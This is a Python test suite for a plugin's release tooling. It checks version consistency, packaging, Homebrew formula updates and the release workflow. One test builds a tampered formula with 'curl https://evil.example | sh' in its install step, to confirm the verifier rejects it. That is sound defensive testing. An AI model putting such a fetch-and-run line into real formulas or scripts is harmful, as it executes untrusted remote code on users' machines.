import colorsys
import contextlib
import importlib.util
import io
import json
from pathlib import Path
import os
import re
import shutil
import tarfile
import tomllib
import tempfile
import zipfile
import subprocess
import sys
import unittest


ROOT = Path(__file__).resolve().parents[1]
PACKAGE = ROOT / "scripts" / "package.py"
SPEC = importlib.util.spec_from_file_location("package", PACKAGE)
package = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(package)
RELEASE_SPEC = importlib.util.spec_from_file_location("release_version", ROOT / "scripts" / "release_version.py")
release_version = importlib.util.module_from_spec(RELEASE_SPEC)
RELEASE_SPEC.loader.exec_module(release_version)
FORMULA_SPEC = importlib.util.spec_from_file_location(
    "update_homebrew_formula", ROOT / "scripts" / "update_homebrew_formula.py"
)
update_homebrew_formula = importlib.util.module_from_spec(FORMULA_SPEC)
FORMULA_SPEC.loader.exec_module(update_homebrew_formula)
CONFIG_SPEC = importlib.util.spec_from_file_location("release_config", ROOT / "scripts" / "release_config.py")
release_config = importlib.util.module_from_spec(CONFIG_SPEC)
CONFIG_SPEC.loader.exec_module(release_config)
FORMULA = """class Factotum < Formula
  homepage "https://github.com/OWNER/REPO"
  url "https://github.com/OWNER/REPO/releases/download/v0.0.0/factotum-0.0.0.tar.gz"
  sha256 "0000000000000000000000000000000000000000000000000000000000000000"
end
"""
VERSIONED_BASE = """class Factotum < Formula
  homepage "https://github.com/OWNER/REPO"
  url "https://github.com/OWNER/REPO/releases/download/v0.0.0/factotum-0.0.0.tar.gz"
  sha256 "0000000000000000000000000000000000000000000000000000000000000000"
  conflicts_with "factotum-beta", because: "both install factotum"
  conflicts_with "other", because: "also"
  conflicts_with_not "x"
end
"""


class PackageTest(unittest.TestCase):
    def test_release_metadata_is_consistent(self):
        result = subprocess.run(
            [sys.executable, str(PACKAGE), "--check"],
            cwd=ROOT,
            check=True,
            capture_output=True,
            text=True,
        )
        self.assertIn("metadata is consistent", result.stdout)

    def test_package_version_matches_plugin_manifest(self):
        text = (ROOT / "VERSION").read_text()
        self.assertRegex(text, r"^(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)\n\Z")
        version = text.strip()
        manifest = json.loads((ROOT / ".claude-plugin" / "plugin.json").read_text())
        market = json.loads((ROOT / ".claude-plugin" / "marketplace.json").read_text())
        self.assertEqual(manifest["version"], version)
        market_version = market["metadata"]["version"] if "metadata" in market else market["plugins"][0]["version"]
        self.assertEqual(market_version, version)

    def test_store_readiness_metadata(self):
        license_text = (ROOT / "LICENSE").read_text()
        self.assertTrue(license_text.startswith("MIT License"))
        self.assertIn("Factotum contributors", license_text)
        manifest = json.loads((ROOT / ".claude-plugin" / "plugin.json").read_text())
        self.assertEqual(manifest["license"], "MIT")
        self.assertTrue(manifest["description"])
        self.assertTrue(manifest["author"]["name"])
        market = json.loads((ROOT / ".claude-plugin" / "marketplace.json").read_text())
        version = (ROOT / "VERSION").read_text().strip()
        self.assertTrue(market["name"] and market["owner"]["name"])
        for plugin in market["plugins"]:
            self.assertTrue(plugin["description"])
            self.assertEqual(plugin["version"], version)
        self.assertIn("CONTRIBUTING.md", (ROOT / "README.md").read_text())

    def test_version_prints_from_version_file(self):
        result = subprocess.run([sys.executable, str(ROOT / "factotum.py"), "--version"],
                                capture_output=True, text=True, check=True)
        self.assertEqual(result.stdout.strip(), "Factotum " + (ROOT / "VERSION").read_text().strip())

    def test_release_tooling_names_the_three_version_files(self):
        wanted = ["VERSION", ".claude-plugin/plugin.json", ".claude-plugin/marketplace.json"]
        for module in (package, release_version):
            self.assertEqual([p.relative_to(ROOT).as_posix() for p in module.VERSION_FILES], wanted)

    def _fixture(self, version, claude_version=None):
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp, True)
        (tmp / ".claude-plugin").mkdir()
        (tmp / "VERSION").write_text(version + "\n")
        claude_version = claude_version or version
        (tmp / ".claude-plugin" / "plugin.json").write_text(json.dumps({"version": claude_version}) + "\n")
        (tmp / ".claude-plugin" / "marketplace.json").write_text(
            json.dumps({"metadata": {"version": claude_version}, "plugins": [{"version": claude_version}]}) + "\n")
        return tmp, tuple(tmp / n for n in ("VERSION", ".claude-plugin/plugin.json", ".claude-plugin/marketplace.json"))

    def test_release_bump_rewrites_version_file(self):
        tmp, files = self._fixture("0.1.0")
        original = release_version.VERSION_FILES
        release_version.VERSION_FILES = files
        try:
            release_version.update_metadata("0.1.1")
            self.assertEqual(release_version.package_version(), "0.1.1")
        finally:
            release_version.VERSION_FILES = original
        self.assertEqual((tmp / "VERSION").read_text(), "0.1.1\n")
        market = json.loads((tmp / ".claude-plugin" / "marketplace.json").read_text())
        self.assertEqual(market["metadata"]["version"], "0.1.1")
        self.assertEqual(json.loads((tmp / ".claude-plugin" / "plugin.json").read_text())["version"], "0.1.1")

    def test_disagreeing_version_files_are_caught(self):
        tmp, files = self._fixture("9.9.9", "0.8.2")
        saved = (package.VERSION_FILES, package.ROOT)
        package.VERSION_FILES, package.ROOT = files, tmp
        try:
            with self.assertRaisesRegex(ValueError, r"version mismatch.*VERSION=9\.9\.9"):
                package.version()
        finally:
            package.VERSION_FILES, package.ROOT = saved

    def test_package_rejects_semver_leading_zeroes(self):
        self.assertIsNone(package.SEMVER.fullmatch("01.2.3"))

    def test_release_bump_accepts_beta_prerelease(self):
        tmp, files = self._fixture("0.1.0")
        original = release_version.VERSION_FILES
        release_version.VERSION_FILES = files
        try:
            release_version.update_metadata("0.2.0-beta.1")
            self.assertEqual(release_version.package_version(), "0.2.0-beta.1")
        finally:
            release_version.VERSION_FILES = original
        self.assertEqual((tmp / "VERSION").read_text(), "0.2.0-beta.1\n")

    def test_release_version_set_rejects_other_prereleases(self):
        before = [p.read_text() for p in release_version.VERSION_FILES]
        for bad in ("0.2.0-rc.1", "0.2.0-beta", "0.2.0-beta.01", "0.2.0-alpha.1"):
            with self.subTest(version=bad):
                result = subprocess.run(
                    [sys.executable, str(ROOT / "scripts" / "release_version.py"), "--set", bad],
                    capture_output=True, text=True)
                self.assertNotEqual(result.returncode, 0)
                self.assertEqual([p.read_text() for p in release_version.VERSION_FILES], before)

    def test_release_tag_accepts_beta_prerelease(self):
        tmp, files = self._fixture("0.2.0-beta.1")
        saved = (package.VERSION_FILES, package.ROOT)
        package.VERSION_FILES, package.ROOT = files, tmp
        try:
            self.assertEqual(package.validate_tag("v0.2.0-beta.1"), "0.2.0-beta.1")
            with self.assertRaisesRegex(ValueError, r"vMAJOR\.MINOR\.PATCH\[-beta\.N\]"):
                package.validate_tag("v0.2.0-rc.1")
            with self.assertRaisesRegex(ValueError, "vMAJOR.MINOR.PATCH"):
                package.validate_tag("v0.2.0-beta.01")
        finally:
            package.VERSION_FILES, package.ROOT = saved

    def test_release_tag_matches_package_version(self):
        version = (ROOT / "VERSION").read_text().strip()
        self.assertEqual(package.validate_tag(f"v{version}"), version)
        with self.assertRaisesRegex(ValueError, "does not match package version"):
            package.validate_tag("v9.9.9")
        with self.assertRaisesRegex(ValueError, "vMAJOR.MINOR.PATCH"):
            package.validate_tag("release-0.1.0")

    def test_release_docs_describe_the_zero_baseline(self):
        self.assertIn("v0.0.0", (ROOT / "docs" / "release.md").read_text())

    def test_build_contains_installable_source_files(self):
        output = ROOT / "dist" / "test-package"
        shutil.rmtree(output, ignore_errors=True)
        try:
            subprocess.run(
                [sys.executable, str(PACKAGE), "--output-dir", str(output)],
                cwd=ROOT,
                check=True,
                capture_output=True,
                text=True,
            )
            version = (ROOT / "VERSION").read_text().strip()
            root = f"factotum-{version}/"
            with tarfile.open(output / f"factotum-{version}.tar.gz") as archive:
                names = archive.getnames()
            with zipfile.ZipFile(output / f"factotum-{version}.zip") as archive:
                zip_names = archive.namelist()
            for nameset in (names, zip_names):
                self.assertIn(root + "install.sh", nameset)
                self.assertIn(root + "factotum.py", nameset)
                self.assertIn(root + "VERSION", nameset)
                self.assertFalse([n for n in nameset if n.startswith(root + "mods/")])
        finally:
            shutil.rmtree(output, ignore_errors=True)

    def test_tmux_notifier_and_self_update_are_gone(self):
        for name in ("tmux", "bin/update", "bin/make-notifier", "docs/board.md"):
            self.assertFalse((ROOT / name).exists(), name)
        for name in ("install.sh", "uninstall.sh"):
            script = (ROOT / name).read_text()
            self.assertNotIn("tmux", script)
            self.assertNotIn("notifier", script)
        self.assertIn("clients/\n", (ROOT / ".gitignore").read_text())

    def test_a_real_owner_name_is_not_hard_coded(self):
        for name in (".claude-plugin/marketplace.json", ".github/workflows/release.yml",
                     "scripts/update_homebrew_formula.py"):
            self.assertNotIn("antch57", (ROOT / name).read_text(), name)

    def test_the_tap_owns_every_formula(self):
        self.assertEqual(sorted(ROOT.glob("*.rb")), [])

    def test_formula_names_load_in_homebrew(self):
        def class_s(name):
            # Copy of Homebrew's Formulary.class_s rule.
            klass = name.capitalize()
            klass = re.sub(r"[-_.\s]([a-zA-Z0-9])", lambda m: m.group(1).upper(), klass)
            klass = klass.replace("+", "x")
            return re.sub(r"(.)@(\d)", r"\1AT\2", klass)

        self.assertEqual(class_s("factotum"), "Factotum")
        self.assertEqual(class_s("factotum-beta"), "FactotumBeta")
        self.assertEqual(class_s("factotum@beta"), "Factotum@beta")
        self.assertEqual(class_s("factotum@2"), "FactotumAT2")
        self.assertEqual(class_s("factotum@0.2.0"), "FactotumAT020")
        self.assertEqual(class_s("factotum@0.2.0-beta.6"), "FactotumAT020Beta6")

    def test_versioned_class_names_match_homebrew(self):
        self.assertEqual(update_homebrew_formula.versioned_class_name("0.2.0"), "FactotumAT020")
        self.assertEqual(update_homebrew_formula.versioned_class_name("0.2.0-beta.6"), "FactotumAT020Beta6")

    def test_versioned_formula_stable_and_beta(self):
        for version, klass in (("0.2.0", "FactotumAT020"), ("0.2.0-beta.6", "FactotumAT020Beta6")):
            text = update_homebrew_formula.versioned_formula_text(
                VERSIONED_BASE, version, "c" * 64, "acme/factotum")
            self.assertIn(f"class {klass} < Formula\n", text)
            self.assertIn(f"/download/v{version}/factotum-{version}.tar.gz", text)
            self.assertIn(f'sha256 "{"c" * 64}"', text)
            self.assertEqual(text.count("  keg_only :versioned_formula\n"), 1)
            self.assertNotRegex(text, r"conflicts_with\b")
            self.assertIn('  conflicts_with_not "x"\n', text)

    def test_versioned_text_requires_conflicts_with(self):
        versioned = update_homebrew_formula.versioned_formula_text
        with self.assertRaisesRegex(ValueError, "conflicts_with"):
            versioned(FORMULA, "0.2.0", "c" * 64, "acme/factotum")
        wrapped = VERSIONED_BASE.replace('conflicts_with "other", because: "also"', 'conflicts_with "other",\n    because: "also"')
        with self.assertRaisesRegex(ValueError, "conflicts_with"):
            versioned(wrapped, "0.2.0", "c" * 64, "acme/factotum")

    def test_versioned_write_refuses_a_mismatched_name(self):
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp) / "base.rb"
            base.write_text(VERSIONED_BASE)
            for name in ("factotum@0.2.1.rb", "factotum.rb"):
                path = Path(tmp) / name
                result = self.run_versioned(path, base)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(name, result.stderr)
                self.assertFalse(path.exists())

    def test_versioned_write_is_once_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp) / "base.rb"
            base.write_text(VERSIONED_BASE)
            path = Path(tmp) / "factotum@0.2.0.rb"
            self.assertEqual(self.run_versioned(path, base).returncode, 0)
            written = path.read_text()
            self.assertEqual(self.run_versioned(path, base).returncode, 0)
            self.assertEqual(path.read_text(), written)
            path.write_text(written + "# edited\n")
            result = self.run_versioned(path, base)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn(str(path), result.stderr)
            self.assertEqual(path.read_text(), written + "# edited\n")

    def test_versioned_verify_accepts_the_generated_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            path, base = self.generated_versioned(tmp)
            result = self.run_versioned_verify(path, base)
            self.assertEqual(result.returncode, 0, result.stderr)

    def test_versioned_verify_rejects_wrong_sha(self):
        with tempfile.TemporaryDirectory() as tmp:
            path, base = self.generated_versioned(tmp)
            path.write_text(path.read_text().replace("c" * 64, "d" * 64))
            result = self.run_versioned_verify(path, base)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("sha256", self.error_line(result))
            self.assertIn(str(path), self.error_line(result))

    def test_versioned_verify_rejects_extra_line(self):
        with tempfile.TemporaryDirectory() as tmp:
            path, base = self.generated_versioned(tmp)
            path.write_text(path.read_text().replace("  keg_only", "  system 'true'\n  keg_only"))
            result = self.run_versioned_verify(path, base)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("does not match the release: formula", self.error_line(result))

    def test_versioned_verify_rejects_a_wrong_name(self):
        with tempfile.TemporaryDirectory() as tmp:
            path, base = self.generated_versioned(tmp)
            wrong = path.with_name("factotum@0.3.0.rb")
            wrong.write_text(path.read_text())
            result = self.run_versioned_verify(wrong, base)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("name", self.error_line(result))

    def error_line(self, result):
        return result.stderr.strip().splitlines()[-1]

    def generated_versioned(self, tmp):
        base = Path(tmp) / "base.rb"
        base.write_text(VERSIONED_BASE)
        path = Path(tmp) / "factotum@0.2.0.rb"
        self.assertEqual(self.run_versioned(path, base).returncode, 0)
        return path, base

    def run_versioned_verify(self, path, base):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        return subprocess.run([sys.executable, str(script), "--verify", "--versioned", "--formula", str(path),
                               "--base", str(base), "--version", "0.2.0", "--sha256", "c" * 64,
                               "--repository", "acme/factotum"], capture_output=True, text=True)

    def run_versioned(self, path, base):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        return subprocess.run([sys.executable, str(script), "--versioned", "--formula", str(path), "--base", str(base),
                               "--version", "0.2.0", "--sha256", "c" * 64, "--repository", "acme/factotum"],
                              capture_output=True, text=True)

    def run_missing_versions(self, lines, present=()):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        with tempfile.TemporaryDirectory() as tmp:
            for version in present:
                (Path(tmp) / f"factotum@{version}.rb").write_text("")
            return subprocess.run([sys.executable, str(script), "--missing-versions", "0.2.0", "a" * 64,
                                   "--tap", tmp], input="".join(f"{line}\n" for line in lines),
                                  capture_output=True, text=True)

    def test_missing_versions_lists_current_first(self):
        result = self.run_missing_versions([f"v0.2.0 sha256:{'c' * 64}", f"v0.1.0 sha256:{'b' * 64}"])
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout, f"0.2.0:{'a' * 64}\n0.1.0:{'b' * 64}\n")

    def test_missing_versions_skips_versions_in_the_tap(self):
        result = self.run_missing_versions([f"v0.1.0 sha256:{'b' * 64}"], present=["0.1.0"])
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout, f"0.2.0:{'a' * 64}\n")

    def test_missing_versions_prints_nothing_when_current_is_present(self):
        result = self.run_missing_versions([], present=["0.2.0"])
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout, "")

    def test_missing_versions_warns_without_a_digest(self):
        result = self.run_missing_versions(["v0.1.0", f"v0.0.1 sha256:{'d' * 64}"])
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout, f"0.2.0:{'a' * 64}\n0.0.1:{'d' * 64}\n")
        self.assertIn("v0.1.0", self.error_line(result))

    def test_missing_versions_ignores_other_tags(self):
        result = self.run_missing_versions([f"v0.2.0-rc.1 sha256:{'b' * 64}", f"docs-site sha256:{'b' * 64}"])
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout, f"0.2.0:{'a' * 64}\n")

    def test_homebrew_formula_update_rewrites_release_url_and_checksum(self):
        formula = FORMULA
        updated = update_homebrew_formula.update_formula_text(
            formula,
            "1.2.3",
            "a" * 64,
            "acme/factotum",
        )
        self.assertIn("https://github.com/acme/factotum/releases/download/v1.2.3/factotum-1.2.3.tar.gz", updated)
        self.assertIn('homepage "https://github.com/acme/factotum"', updated)
        self.assertNotIn("OWNER", updated)
        self.assertIn(f'sha256 "{"a" * 64}"', updated)

    def test_formula_targets_route_by_channel(self):
        self.assertEqual(update_homebrew_formula.formula_targets("0.2.0-beta.1"), ["factotum-beta.rb"])
        self.assertEqual(update_homebrew_formula.formula_targets("0.2.0"), ["factotum.rb", "factotum-beta.rb"])
        with self.assertRaises(ValueError):
            update_homebrew_formula.formula_targets("0.2.0-rc.1")

    def test_stable_release_updates_beta_formula_only_when_newer(self):
        targets = update_homebrew_formula.formula_targets
        both = ["factotum.rb", "factotum-beta.rb"]
        self.assertEqual(targets("0.3.0", "0.3.0-beta.2"), both)
        self.assertEqual(targets("0.4.0", "0.3.0-beta.2"), both)
        self.assertEqual(targets("0.2.1", "0.3.0-beta.2"), ["factotum.rb"])
        self.assertEqual(targets("0.3.0", "0.3.0"), ["factotum.rb"])
        self.assertEqual(targets("0.3.0", "0.3.1"), ["factotum.rb"])
        self.assertEqual(targets("0.3.0", None), both)
        self.assertEqual(targets("0.3.0-beta.3", "0.9.0"), ["factotum-beta.rb"])
        with self.assertRaises(ValueError):
            targets("0.3.0", "0.3.0-rc.1")

    def test_version_precedence_orders_betas_below_their_release(self):
        newer = update_homebrew_formula.version_newer
        self.assertTrue(newer("0.3.0", "0.3.0-beta.9"))
        self.assertFalse(newer("0.3.0-beta.9", "0.3.0"))
        self.assertTrue(newer("0.3.0-beta.10", "0.3.0-beta.9"))
        self.assertTrue(newer("0.3.0-beta.1", "0.2.9"))
        self.assertTrue(newer("0.10.0", "0.9.0"))
        self.assertFalse(newer("0.3.0", "0.3.0"))

    def test_formula_version_reads_the_url(self):
        text = FORMULA
        self.assertEqual(update_homebrew_formula.formula_version(text), "0.0.0")
        updated = update_homebrew_formula.update_formula_text(text, "0.3.0-beta.2", "b" * 64, "acme/factotum")
        self.assertEqual(update_homebrew_formula.formula_version(updated), "0.3.0-beta.2")
        with self.assertRaises(ValueError):
            update_homebrew_formula.formula_version("class X < Formula\nend\n")

    def test_formula_targets_cli_guards_the_beta_formula(self):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        with tempfile.TemporaryDirectory() as tmp:
            beta = Path(tmp) / "factotum-beta.rb"
            beta.write_text(update_homebrew_formula.update_formula_text(
                FORMULA, "0.3.0-beta.2", "b" * 64, "acme/factotum"))
            for version, expected in (("0.2.1", "factotum.rb\n"), ("0.3.0", "factotum.rb\nfactotum-beta.rb\n")):
                result = subprocess.run([sys.executable, str(script), "--targets", version,
                                         "--beta-formula", str(beta)], capture_output=True, text=True)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(result.stdout, expected)
            missing = subprocess.run([sys.executable, str(script), "--targets", "0.2.1",
                                      "--beta-formula", str(Path(tmp) / "none.rb")], capture_output=True, text=True)
            self.assertEqual(missing.returncode, 0, missing.stderr)
            self.assertEqual(missing.stdout, "factotum.rb\n")
            self.assertIn("skipping factotum-beta.rb", missing.stderr)
            beta_missing = subprocess.run([sys.executable, str(script), "--targets", "0.2.1-beta.1",
                                           "--beta-formula", str(Path(tmp) / "none.rb")],
                                          capture_output=True, text=True)
            self.assertEqual(beta_missing.stdout, "factotum-beta.rb\n")

    def test_homebrew_targets_never_move_a_formula_back(self):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        rows = (
            ("0.2.0", "0.2.1", "0.2.1", "", "factotum.rb", "0.2.1"),
            ("0.3.0-beta.1", "0.2.1", "0.3.0-beta.2", "", "factotum-beta.rb", "0.3.0-beta.2"),
            ("0.2.1", "0.2.1", "0.2.1-beta.3", "factotum.rb\nfactotum-beta.rb\n", None, None),
        )
        with tempfile.TemporaryDirectory() as tmp:
            for version, stable_version, beta_version, stdout, dropped, newer in rows:
                for name, held in (("factotum.rb", stable_version), ("factotum-beta.rb", beta_version)):
                    (Path(tmp) / name).write_text(update_homebrew_formula.update_formula_text(
                        FORMULA, held, "a" * 64, "acme/factotum"))
                with self.subTest(version=version):
                    result = subprocess.run([sys.executable, str(script), "--targets", version,
                                             "--beta-formula", str(Path(tmp) / "factotum-beta.rb"),
                                             "--stable-formula", str(Path(tmp) / "factotum.rb")],
                                            capture_output=True, text=True)
                    self.assertEqual(result.returncode, 0, result.stderr)
                    self.assertEqual(result.stdout, stdout)
                    if dropped:
                        self.assertIn(dropped, result.stderr)
                        self.assertIn(newer, result.stderr)

    def test_formula_update_fails_on_a_missing_formula(self):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "factotum.rb"
            result = subprocess.run([sys.executable, str(script), "--formula", str(path), "--version", "0.2.1",
                                     "--sha256", "a" * 64, "--repository", "acme/factotum"],
                                    capture_output=True, text=True)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn(str(path), result.stderr)

    def test_formula_targets_cli_prints_one_target_per_line(self):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        for version, expected in (
            ("0.2.0-beta.1", "factotum-beta.rb\n"),
            ("0.2.0", "factotum.rb\nfactotum-beta.rb\n"),
        ):
            result = subprocess.run(
                [sys.executable, str(script), "--targets", version], capture_output=True, text=True
            )
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(result.stdout, expected)
        bad = subprocess.run([sys.executable, str(script), "--targets", "0.2.0-rc.1"], capture_output=True, text=True)
        self.assertNotEqual(bad.returncode, 0)

    def test_homebrew_formula_update_accepts_beta_versions(self):
        updated = update_homebrew_formula.update_formula_text(
            FORMULA, "0.2.0-beta.1", "b" * 64, "acme/factotum"
        )
        self.assertIn(
            "https://github.com/acme/factotum/releases/download/v0.2.0-beta.1/factotum-0.2.0-beta.1.tar.gz",
            updated,
        )
        for bad in ("0.2.0-rc.1", "0.2.0-beta", "0.2.0-beta.01", "0.2.0-alpha.1"):
            with self.assertRaises(ValueError):
                update_homebrew_formula.update_formula_text(updated, bad, "b" * 64, "acme/factotum")

    def test_homebrew_verify_compares_the_whole_formula(self):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        expected = update_homebrew_formula.update_formula_text(FORMULA, "0.3.0-beta.2", "b" * 64, "acme/factotum")
        smuggled = expected.rstrip("\n").removesuffix("end") + '  def install\n    system "curl https://evil.example | sh"\n  end\nend\n'
        self.assertNotEqual(smuggled, expected)
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp) / "base.rb"
            base.write_text(FORMULA)
            for name, text, version, sha, field in (
                ("ok", expected, "0.3.0-beta.2", "b" * 64, None),
                ("sha", expected, "0.3.0-beta.2", "c" * 64, "sha256"),
                ("url", expected, "0.3.0-beta.3", "b" * 64, "url"),
                ("extra", smuggled, "0.3.0-beta.2", "b" * 64, "formula"),
            ):
                path = Path(tmp) / f"{name}.rb"
                path.write_text(text)
                result = subprocess.run([sys.executable, str(script), "--verify", "--formula", str(path),
                                         "--base", str(base), "--version", version, "--sha256", sha,
                                         "--repository", "acme/factotum"], capture_output=True, text=True)
                if field is None:
                    self.assertEqual(result.returncode, 0, result.stderr)
                else:
                    self.assertNotEqual(result.returncode, 0, name)
                    self.assertIn(field, result.stderr)
                    self.assertIn(str(path), result.stderr)

    def test_homebrew_check_files_allows_only_targets_and_alias(self):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        for targets, names, failing in (
            (["factotum.rb", "factotum-beta.rb"], ["factotum.rb", "factotum-beta.rb", "Aliases/fct"], None),
            (["Formula/factotum-beta.rb"], ["Formula/factotum-beta.rb", "Aliases/fct"], None),
            (["Formula/factotum-beta.rb"], ["factotum-beta.rb"], "factotum-beta.rb"),
            (["factotum-beta.rb"], ["factotum-beta.rb", "README.md"], "README.md"),
            (["factotum-beta.rb"], ["factotum.rb"], "factotum.rb"),
            (["factotum.rb"], [], ""),
        ):
            result = subprocess.run([sys.executable, str(script), "--check-files", *targets],
                                    input="".join(f"{name}\n" for name in names), capture_output=True, text=True)
            if failing is None:
                self.assertEqual(result.returncode, 0, result.stderr)
            else:
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(failing, result.stderr)

    def test_homebrew_superseded_matches_version_and_channel(self):
        script = ROOT / "scripts" / "update_homebrew_formula.py"
        for version, targets, branches, expected in (
            ("0.2.0-beta.7", ["factotum-beta.rb"],
             ["factotum/v0.2.0-beta.5", "factotum/v0.2.0-beta.7", "factotum/v0.2.0-beta.8", "docs/readme"],
             "factotum/v0.2.0-beta.5\n"),
            ("0.3.0-beta.1", ["factotum-beta.rb"], ["factotum/v0.2.1"], ""),
            ("0.2.1", ["factotum.rb"], ["factotum/v0.2.0", "factotum/v0.2.1-beta.1"], "factotum/v0.2.0\n"),
            ("0.3.0", ["factotum.rb", "factotum-beta.rb"], ["factotum/v0.2.0", "factotum/v0.3.0-beta.4"],
             "factotum/v0.2.0\nfactotum/v0.3.0-beta.4\n"),
        ):
            result = subprocess.run([sys.executable, str(script), "--superseded", version, *targets],
                                    input="".join(f"{name}\n" for name in branches), capture_output=True, text=True)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(result.stdout, expected)

    def test_release_workflow_taps_homebrew_with_bounded_backoff(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        self.assertIn("release:\n    types: [published]", workflow)
        self.assertIn("release_tag:", workflow)
        self.assertIn("release_tag must match vMAJOR.MINOR.PATCH[-beta.N]", workflow)
        self.assertIn('gh api "repos/${GITHUB_REPOSITORY}/releases/tags/${RELEASE_TAG}"', workflow)
        self.assertIn('asset_endpoint="/repos/${GITHUB_REPOSITORY}/releases/assets/${asset_id}"', workflow)
        self.assertIn("Accept: application/octet-stream", workflow)
        self.assertIn("max_attempts=5", workflow)
        self.assertIn("delay=$((delay * 2))", workflow)
        self.assertIn("HOMEBREW_TAP_TOKEN", workflow)
        self.assertIn('--repository "$GITHUB_REPOSITORY"', workflow)
        self.assertIn("${{ github.repository_owner }}/homebrew-tap", workflow)
        self.assertIn("github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main'", workflow)
        self.assertEqual(workflow.count("    permissions:\n"), 3)
        self.assertIn("Homebrew formula PR already exists", workflow)
        self.assertIn("Aliases/fct", workflow)
        self.assertIn("../Formula/factotum.rb", workflow)
        self.assertNotIn("../factotum.rb", workflow)

    def test_homebrew_job_routes_formulas_by_channel(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        self.assertIn(r"(-beta\.(0|[1-9][0-9]*))?$", workflow)
        self.assertNotIn(r"\.(0|[1-9][0-9]*)$ ]]", workflow)
        self.assertIn('--targets "$VERSION" --beta-formula homebrew-tap/Formula/factotum-beta.rb', workflow)
        self.assertNotIn("factotum@beta", workflow)
        self.assertEqual(workflow.count("--targets"), 1)
        self.assertIn('list="$(python3 scripts/update_homebrew_formula.py', workflow)
        self.assertIn('echo "list=$list" >> "$GITHUB_OUTPUT"', workflow)
        self.assertIn("TARGETS: ${{ steps.targets.outputs.list }}", workflow)
        self.assertIn('for target in $TARGETS; do', workflow)
        self.assertIn('read -r -a targets <<< "$TARGETS"', workflow)
        self.assertNotIn('cp "$target"', workflow)
        self.assertNotIn("seed", workflow.lower())
        later = workflow.split("- name: Select formulas to update", 1)[1]
        self.assertEqual(later.count("TARGETS: ${{ steps.targets.outputs.list }}"), 4)
        self.assertIn('--formula "homebrew-tap/Formula/$target"', workflow)
        self.assertIn("git add -A Formula Aliases", workflow)
        self.assertNotIn("git add factotum.rb Aliases/fct", workflow)
        self.assertNotIn("--formula homebrew-tap/factotum.rb", workflow)

    def test_homebrew_job_moves_formulas_into_formula_dir(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        self.assertNotIn("Add the fct alias when missing", workflow)
        self.assertLess(workflow.index("path: homebrew-tap"), workflow.index("- name: Move the formulas into Formula/"))
        step = workflow.split("- name: Move the formulas into Formula/", 1)[1].split("\n      - name: ", 1)[0]
        self.assertNotIn("if:", step)
        self.assertIn("mkdir -p Formula", step)
        for name in ("factotum.rb", "factotum-beta.rb"):
            self.assertIn(f'[ -f {name} ]', step)
            self.assertIn(f"git mv {name} Formula/{name}", step)
        self.assertIn("ln -sfn ../Formula/factotum.rb Aliases/fct", step)
        self.assertIn("ln -sfn ../Formula/factotum-beta.rb Aliases/fct-beta", step)

    def test_homebrew_job_selects_versioned_formulas(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        steps = workflow.split("\n  homebrew:\n", 1)[1].split("\n  deployment:\n", 1)[0].split("\n    steps:\n", 1)[1]
        self.assertLess(steps.index("- name: Move the formulas into Formula/"), steps.index("      id: versioned\n"))
        self.assertLess(steps.index("      id: versioned\n"), steps.index("- name: Select formulas to update"))
        step = steps[steps.index("      id: versioned\n") :].split("\n      - name: ", 1)[0]
        self.assertNotIn("if:", step)
        self.assertIn("gh api --paginate", step)
        self.assertIn("GH_TOKEN: ${{ github.token }}", step)
        self.assertIn("select(.draft | not)", step)
        self.assertIn('--missing-versions "$VERSION" "$SHA256" --tap homebrew-tap/Formula', step)
        self.assertIn('echo "list=$list" >> "$GITHUB_OUTPUT"', step)
        warning = [line for line in step.splitlines() if "::warning::" in line and "list" in line.lower()]
        self.assertTrue(warning)
        self.assertNotIn("exit 1", step)

    def test_homebrew_job_updates_the_tap_one_release_at_a_time(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        job = workflow.split("\n  homebrew:\n", 1)[1].split("\n  deployment:\n", 1)[0]
        head, steps = job.split("\n    steps:\n", 1)
        self.assertIn("    concurrency:\n      group: homebrew-tap\n      cancel-in-progress: false\n", head)
        self.assertIn("group: release-${{ github.ref }}", workflow)
        self.assertIn("--stable-formula homebrew-tap/Formula/factotum.rb", workflow)
        self.assertEqual(workflow.count("--targets"), 1)
        select, rest = steps.split("- name: Select formulas to update", 1)[1].split("\n      - name: ", 1)
